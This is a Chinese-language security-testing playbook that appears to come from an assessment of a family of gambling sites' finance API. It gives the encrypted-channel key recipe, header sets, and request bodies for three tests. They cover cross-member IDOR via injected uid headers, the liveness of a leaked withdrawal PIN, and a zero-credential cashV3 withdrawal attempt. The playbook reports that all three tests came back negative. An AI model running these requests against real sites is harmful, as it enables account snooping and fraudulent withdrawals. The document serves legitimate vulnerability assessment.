# getUserBankCardList 零凭据读口：可利用性判别三件套（全部证否收口）

## 适用条件
- 同族博彩站群 `/hall/api/finance/certify/*`（Go 网关，响应头 `X-Env-Go-Biz-Finance-Center: 0`）。
- 已确认「缺 token 头 ⇒ 服务端回落默认 guest 上下文」，某读口明文回吐 `account` / `pinNumber` / `name`。
- 需要回答的核心问题：这条路能否变成 **跨会员读取 / 凭据泄露 / 资金动作**？

## 前提（信道）
```
K1 = md5(staticToken + md5(staticToken))[2:18]
IV = "5421698523412578";  AES-128-CBC + ZeroPadding; 密文裸 base64
头族: sitecode:1932 / platformtype:5 / currency:CNY / language:zh / x-data-mode:chipher
      / content-type:text/plain / domain / origin / referer / device / x-device / x-object-id
```
零凭据 = **整体删除 token 头**（填随机假 token 会被设备门拦 `410099`）。

## 判别一：身份是否可由客户端注入（跨会员 IDOR）
先立**阳性对照**（必须有，否则判不了）：
```
带正式会话 token → POST /hall/api/finance/certify/getUserBankCardList  （body {}）
  期望：回该会话本人卡（例 id=16494539 / name=ZHENG SAN / pinNumber=""）
```
再打四档注入（均**不带 token**）：
```
03  x-object-id: {"uid":"<目标uid>", ...}
04  UserId: <目标uid>
05  useridx: <目标uid>
06  body {"userId":"<目标uid>"}
```
判据：
- 任一档回非 guest 卡 → **跨会员读取成立（critical）**，立刻停手并上报。
- 四档全回落 guest 档（与无 token baseline 逐字节同）→ **IDOR 证否**；机制是服务端缺 token 时回退默认档，不是端点无校验。
- 补充反证：伪造 token（`deadbeef-...`）应回 `410099`「当前设备已被登出」 ⇒ 鉴权层真实存在。

## 判别二：泄露的 PIN 是否是活凭据
```
POST /hall/api/finance/certify/verifyWithdrawalPasswordV2   （无 token）
{"withdrawalPassword":"<泄露PIN>","addWithdrawAccountType":15}
对照：{"withdrawalPassword":"000000", ...}
```
判据：
- 回 `code:1` + `data.key` → **PIN 是活凭据**（会话+PIN 即可铸提现票据），按凭据泄露定级。
- 回 `423` 且与 `000000` **回显完全同构** → **非活凭据**，纯展示字段。
- 注意：本站真实用户卡的 `pinNumber` 字段返回空串，只有 guest 种子档才有 6 位值——这本身就是「演示数据」的强信号。

## 判别三：guest 档是否有任何资金能力
```
POST /hall/api/finance/certify/cashV3   （无 token）
{"id":"<guest卡id>","money":"0.01","isWallet":false,"passwd":"<PIN>","accountType":66,
 "twoStepVerifyInfo":null,"withdrawResetBonus":2,"authVerify":{}}
POST /hall/api/finance/certify/userWalletInfo   （k1 密文空体）
POST /hall/api/finance/certify/withdrawInfoV2   （k1 密文空体）
```
判据（本站实测回显）：
- `cashV3` → `70B「试玩账号无权限，请联系客服！」` ⇒ guest 无出款语义（对照：正式账号会进到金额层 `41050 Incorrect withdrawal amount`）。
- `userWalletInfo` → `75B「用户账号被拉入充值黑名单,请联系管理员」`
- `withdrawInfoV2` → `69B「您的账号无权限，请联系客服」`
- 三条全中 ⇒ **guest 档被三重业务门封死，零凭据无法转化为资金链通道**。

## 常见坑
1. 不做阳性对照就下「跨会员」结论 —— 必须先用正式会话证明端点身份敏感（回本人卡），否则「注入无效」可能是端点本来就固定返回。
2. 用 `token: <random>` 而非删除头 —— 会落到设备门 `410099`，误判为「鉴权正常」。
3. 只看 `pinNumber` 有值就报「凭据泄露」 —— 必须跑 `verifyWithdrawalPasswordV2` 活性对照。
4. 把 `87B 解析包异常` 当作「无权限」 —— 那是**信道未打通**（未测非阴性），不是业务拒绝。
5. `claim/withdrawRecord` 需要 `claimType` 字段，空体必然落 87B 解析层。

## 结论口径
三件套全部证否时，该 finding 应维持 **low（info-expose，脱敏实现不一致）**，定性为「演示种子数据零脱敏展示」，不投入后续预算。真实风险面留给修复建议：一旦共享壳账号下写入真实卡，同一读口会把真实卡号与 PIN 明文暴露给匿名者。